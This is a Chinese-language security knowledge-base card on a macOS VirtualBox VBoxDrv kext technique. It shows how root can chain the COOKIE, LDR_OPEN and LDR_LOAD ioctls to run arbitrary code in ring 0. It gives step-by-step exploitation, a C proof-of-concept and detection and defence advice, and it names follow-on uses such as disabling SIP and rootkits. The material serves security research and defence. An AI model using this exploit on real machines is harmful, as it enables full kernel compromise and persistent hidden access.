---
id: binary-pwn-kernel-macos-virtualbox-vboxdrv-ioctl-ldr-load-pfnmoduleinit-ring0-code-exec
title: macOS VirtualBox kext VBoxDrv：IOServiceOpen(org_virtualbox_SupDrv, cookie 0x64726962) + root 打开 /dev/vboxdrv 走 SUP_IOCTL_COOKIE → LDR_OPEN（RTMemExecAlloc 分配 ring-0 可执行内存）→ LDR_LOAD 把 pfnModuleInit 设为用户传入指针并在内核直接调用，root 获任意 ring-0 代码执行
type: scenario
domain: binary
path: binary/pwn/kernel
technique: macos-virtualbox-vboxdrv-ioctl-ldr-load-pfnmoduleinit-ring0
tags:
- macos
- kernel
- kext
- virtualbox
- vboxdrv
- ioctl
- ring0
- code-execution
- privilege-escalation
- iokit
- supdrv
- pfnmoduleinit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1405
  verified_at: '2026-12-20T04:58:54+08:00'
  notes: 已对照原文全文与图 02-04 核对：IOServiceOpen cookie 0x64726962、/dev/vboxdrv(crw-------) 与 /dev/vboxdrvu(crw-rw-rw-) 权限及 fUnrestricted 分支、SUP_IOCTL_COOKIE/LDR_OPEN/LDR_LOAD 结构与字段、RTMemExecAlloc(cbImageBits+31)、pfnModuleInit 直接调用、LLDB 在 pvImageBase 命中 pushq %rbx 均与原文一致；卡内已注明需 root（非普通用户 LPE）、不涉 SKEL、原文无 CVE 编号与受影响版本声明（5.2.16 为测试环境版本）。dedup 仅命中自身。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-macos-virtualbox-vboxdrv-ioctl-ldr-load-pfnmoduleinit-ring0-code-exec/
draft: false
kb_aliases:
- VirtualBox kext 任意内核代码执行
- VBoxDrv SUP_IOCTL_LDR_LOAD pfnModuleInit
- supdrvIOCtlInnerUnrestricted
- pfnModuleInit 内核函数指针
- /dev/vboxdrv ring0 加载器
- org_virtualbox_SupDrv IOServiceOpen
- SUP_DARWIN_IOSERVICE_COOKIE 0x64726962
- macOS 第三方 kext 提权 ring0
---

## 一句话结论

macOS 上 VirtualBox 的 VBoxDrv kext 经 IOKit 用户客户端（IOServiceOpen 传 type=SUP_DARWIN_IOSERVICE_COOKIE 0x64726962）建立会话后，root 打开 /dev/vboxdrv 走 unrestricted 分支，可用 SUP_IOCTL_COOKIE 取会话 cookie，再用 SUP_IOCTL_LDR_OPEN 让内核以 `RTMemExecAlloc(pImage->cbImageBits + 31)` 分配 ring-0 可执行内存，最后 SUP_IOCTL_LDR_LOAD 把用户传入的 `pfnModuleInit` 存入 pImage 并在内核里直接 `rc = pImage->pfnModuleInit(pImage);` 调用 → 本机 root 获得任意 ring-0 代码执行（可用来禁用 SIP、装 rootkit 或破坏内核内存）。

## 原理

- VBoxDrv 是 VirtualBox 的 Darwin kext（源码在 src/VBox/HostDrivers/Support/darwin），通过 IOKit 用户客户端类 `org_virtualbox_SupDrvClient : public IOUserClient` 暴露接口。`initWithTask` 校验 `u32Type == SUP_DARWIN_IOSERVICE_COOKIE`（PoC 注释为 0x64726962），不匹配直接 return false；`start(IOService *pProvider)` 调 `supdrvCreateSession(&g_DevExt, true /* fUser */, false /* fUnrestricted */, &m_pSession)` 建会话。
- kext 还暴露两个字符设备 `/dev/vboxdrv` 与 `/dev/vboxdrvu`。`VBoxDrvDarwinOpen` 里 `const bool fUnrestricted = minor(Dev) == 0;`：打开时按当前进程在会话哈希表里找已打开会话并设置 fOpened/fUnrestricted/Uid/Gid（找不到或已打开则报错）。权限上 `/dev/vboxdrv` 是 `crw------- root wheel`（仅 root），`/dev/vboxdrvu` 是 `crw-rw-rw-`（所有人可开）；但受限分支 `supdrvIOCtlInnerRestricted` 没有可利用的 IOCTL，必须 root 打开 /dev/vboxdrv 才走 `supdrvIOCtlInnerUnrestricted`。
- IOCTL 处理器有 `VBoxDrvDarwinIOCtl` 与 `VBoxDrvDarwinIOCtlSMAP`：后者先把 EFLAGS.AC 置位关 SMAP 检查（注释：Allow VBox R0 code to touch R3 memory），再调 VBoxDrvDarwinIOCtl，最后恢复标志。VBoxDrvDarwinIOCtl 从请求里取报头后进入所有平台共享的 supdrvIOCtl：校验 `(pReqHdr->fFlags & SUPREQHDR_FLAGS_MAGIC_MASK) == SUPREQHDR_FLAGS_MAGIC` 且 `sizeof(*pReqHdr) <= cbIn/cbOut <= cbReq`，然后按 `pSession->fUnrestricted` 分派到 `supdrvIOCtlInnerUnrestricted(uIOCtl, pDevExt, pSession, pReqHdr)`。
- unrestricted 分支暴露的三个关键 IOCTL：
  - `SUP_IOCTL_COOKIE`：填充 SUPCOOKIE（u32Cookie=SUPCOOKIE_INITIAL_COOKIE、u32SessionCookie、cbIn=SUP_IOCTL_COOKIE_SIZE_IN、cbOut=SUP_IOCTL_COOKIE_SIZE_OUT、fFlags=SUPREQHDR_FLAGS_DEFAULT、u32ReqVersion=SUPDRV_IOC_VERSION、szMagic=SUPCOOKIE_MAGIC、u32MinVersion=0x290001），响应返回 `cookie.u.Out.u32Cookie`/`u32SessionCookie`，后续请求要在 Hdr 里带上。
  - `SUP_IOCTL_LDR_OPEN`：REQ_CHECK_EXPR 校验 cbImageWithTabs>0 且 <16MB、cbImageBits>0 且 < cbImageWithTabs、szName 非空/有终止符/不含非法字符（`;:()[]{}/\|&*%#@!~\`"'` 等）、szFilename 有终止符；进入 `supdrvIOCtl_LdrOpen`，若镜像未由内核扩展加载过就 `pImage->pvImageAlloc = RTMemExecAlloc(pImage->cbImageBits + 31)` 分配 ring-0 可执行内存，经响应 `u.Out.pvImageBase` 返回。
  - `SUP_IOCTL_LDR_LOAD`：接收上面分配的内存基址、镜像数据与函数指针，关键代码 `pImage->pfnModuleInit = pReq->u.In.pfnModuleInit; ... rc = pImage->pfnModuleInit(pImage);` —— 用户控制的指针在 Ring-0 被直接调用。
- 因此 root 可以借「加载 VirtualBox 自身 R0 模块」的 LDR 接口加载任意镜像，并让 pfnModuleInit 指向刚分配的可执行内存里的 shellcode，越权获得与 kext 同等的内核执行能力。文章演示用 LLDB 在内核分配地址下断点即命中 shellcode（`pushq %rbx`），证明执行流已在内核。
- 边界：需要 root（/dev/vboxdrv 权限），不是普通用户 LPE；文章不涉及绕过安全内核扩展加载（SKEL）；原文未给出 CVE 编号与受影响版本声明（kextstat 里的 5.2.16 是作者测试环境版本）。

## 触发条件

- macOS 已安装并加载 VirtualBox kext（kextstat 可见 `org.virtualbox.kext.VBoxDrv`，文章环境 5.2.16，另有 VBoxUSB/VBoxNetFlt/VBoxNetAdp）。
- 攻击者已拥有本机 root，能 `open("/dev/vboxdrv", O_RDWR)`（`/dev/vboxdrvu` 普通用户可开但受限分支无用）。
- 能以 cookie 0x64726962 调 IOServiceOpen 打开 `org_virtualbox_SupDrv` 服务建立会话（open_service 辅助函数）。
- 无需 SKEL 绕过；内核调试环境（LLDB）仅用于验证。

## 利用步骤

1. 打开 IOKit 服务建立会话：IOServiceMatching("org_virtualbox_SupDrv") → IOMasterPort → IOServiceGetMatchingServices → IOIteratorNext → `IOServiceOpen(service, mach_task_self(), 0x64726962, &connect)`（即文中 open_service 示例，注释 "Note the magic flag 0x64726962"）。
2. root 打开 `/dev/vboxdrv`（O_RDWR）：VBoxDrvDarwinOpen 按 minor==0 置 fUnrestricted=true，并关联当前进程的活动会话。
3. `ioctl(fd, SUP_IOCTL_COOKIE, &cookie)`：按 SUPCOOKIE 结构填 Hdr（u32Cookie=SUPCOOKIE_INITIAL_COOKIE、u32SessionCookie=0x41424344、cbIn/cbOut、fFlags=SUPREQHDR_FLAGS_DEFAULT）、u.In.u32ReqVersion=SUPDRV_IOC_VERSION、szMagic=SUPCOOKIE_MAGIC、u32MinVersion=0x290001、Hdr.rc=VERR_INTERNAL_ERROR；读回 u.Out.u32Cookie/u32SessionCookie。
4. `ioctl(fd, SUP_IOCTL_LDR_OPEN, &ldropen)`：Hdr 带 cookie 与 session cookie、cbIn=sizeof(SUPLDROPEN)、cbOut=SUP_IOCTL_LDR_OPEN_SIZE_OUT、cbImageWithTabs=100、cbImageBits=80、szFilename="/tmp/ignored"、szName="XPN3"；读回 `u.Out.pvImageBase`（RTMemExecAlloc 分配的 ring-0 可执行内存；可先在 LLDB 对这块地址下断点）。
5. 准备 SUPLDRLOAD ldr：Hdr 带 cookie 与 session cookie、cbIn=SUP_IOCTL_LDR_LOAD_SIZE_IN(100)、cbOut=2080、fFlags=SUPREQHDR_FLAGS_DEFAULT；u.In.cbImageWithTabs=100、cbImageBits=80、pvImageBase=上一步返回值、abImage=shellcode、`pfnModuleInit=ldropen.u.Out.pvImageBase`；`ioctl(fd, SUP_IOCTL_LDR_LOAD, ldr)` → 内核执行 pfnModuleInit(pImage)，shellcode 在 ring-0 运行。
6. 验证：LLDB `b 0xffffff806ffcd020`（pvImageBase）后运行 PoC，命中 `pushq %rbx`（截图为 10.13.6 类开发内核下的地址），Target: (kernel) stopped。

## PoC

按文中代码整理（原文含全角引号、漏分号、未声明的 pause 等笔误，编译前需修正）：

```c
io_connect_t conn = open_service("org_virtualbox_SupDrv");   /* IOServiceOpen(..., 0x64726962, &connect) */
int fd = open("/dev/vboxdrv", O_RDWR);

SUPCOOKIE cookie;
memset(&cookie, 0, sizeof(cookie));
cookie.Hdr.u32Cookie = SUPCOOKIE_INITIAL_COOKIE;
cookie.Hdr.u32SessionCookie = 0x41424345;
cookie.Hdr.cbIn = SUP_IOCTL_COOKIE_SIZE_IN;
cookie.Hdr.cbOut = SUP_IOCTL_COOKIE_SIZE_OUT;
cookie.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
cookie.u.In.u32ReqVersion = SUPDRV_IOC_VERSION;
strcpy(cookie.u.In.szMagic, SUPCOOKIE_MAGIC);
cookie.u.In.u32MinVersion = 0x290001;
cookie.Hdr.rc = VERR_INTERNAL_ERROR;
ioctl(fd, SUP_IOCTL_COOKIE, &cookie);

SUPLDROPEN ldropen;
memset(&ldropen, 0, sizeof(ldropen));
ldropen.Hdr.u32Cookie = cookie.u.Out.u32Cookie;
ldropen.Hdr.u32SessionCookie = cookie.u.Out.u32SessionCookie;
ldropen.Hdr.cbIn = sizeof(SUPLDROPEN);
ldropen.Hdr.cbOut = SUP_IOCTL_LDR_OPEN_SIZE_OUT;
ldropen.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
ldropen.u.In.cbImageWithTabs = 100;
ldropen.u.In.cbImageBits = 80;
strcpy(ldropen.u.In.szFilename, "/tmp/ignored");
strncpy(ldropen.u.In.szName, "XPN3", 3);
ioctl(fd, SUP_IOCTL_LDR_OPEN, &ldropen);      /* u.Out.pvImageBase = ring-0 RX 内存 */

SUPLDRLOAD *ldr = calloc(1, 9999);
memcpy(ldr->u.In.abImage, shellcode, sizeof(shellcode));
ldr->Hdr.u32Cookie = cookie.u.Out.u32Cookie;
ldr->Hdr.u32SessionCookie = cookie.u.Out.u32SessionCookie;
ldr->Hdr.cbIn = SUP_IOCTL_LDR_LOAD_SIZE_IN(100);
ldr->Hdr.cbOut = 2080;
ldr->Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
ldr->u.In.cbImageWithTabs = 100;
ldr->u.In.cbImageBits = 80;
ldr->u.In.pvImageBase = ldropen.u.Out.pvImageBase;
ldr->u.In.pfnModuleInit = ldropen.u.Out.pvImageBase;   /* 用户代码指针，内核里被调用 */
ioctl(fd, SUP_IOCTL_LDR_LOAD, ldr);
```

## 变体与关联

- 拿到 ring-0 代码执行后可链到修改 boot_args 禁用 SIP（同文另一卡 binary-pwn-kernel-macos-sip-disable-boot-args-csractiveconfig-kaslr-stack-backtrace），或做 rootkit/破坏内核内存。
- 关联：macOS 内核调试卡 code-analysis-reverse-macos-kernel-debugging-kdk-firewire-lldb-kdp（LLDB/KDP 环境搭建）；同目录内核利用卡（KASLR 绕过、任意写等）。
- 变体：VBoxDrvDarwinIOCtlSMAP 在调用前后开/关 EFLAGS.AC，若能在该区间找到内存破坏点可返回到用户态 shellcode；本文的 LDR 路径直接是内核调用用户指针。
- 边界：需要 root + 已加载 VBoxDrv kext；/dev/vboxdrvu 受限分支无可用 IOCTL；不涉及 SKEL 绕过。

## 检测与防御

- 检测：监控对 /dev/vboxdrv 的可疑 IOCTL（SUP_IOCTL_LDR_OPEN/LDR_LOAD 与非 VirtualBox 进程调用）；监控以 type=0x64726962 对 org_virtualbox_SupDrv 的 IOServiceOpen；监控 RTMemExecAlloc 分配的可执行内核内存被执行。
- 防御：高安全主机不安装 VirtualBox 或卸载其 kext；保持 SIP 与 SKEL 启用；最小化 root 权限；及时升级 VirtualBox；对内核代码注入与非法 kext 加载做审计。
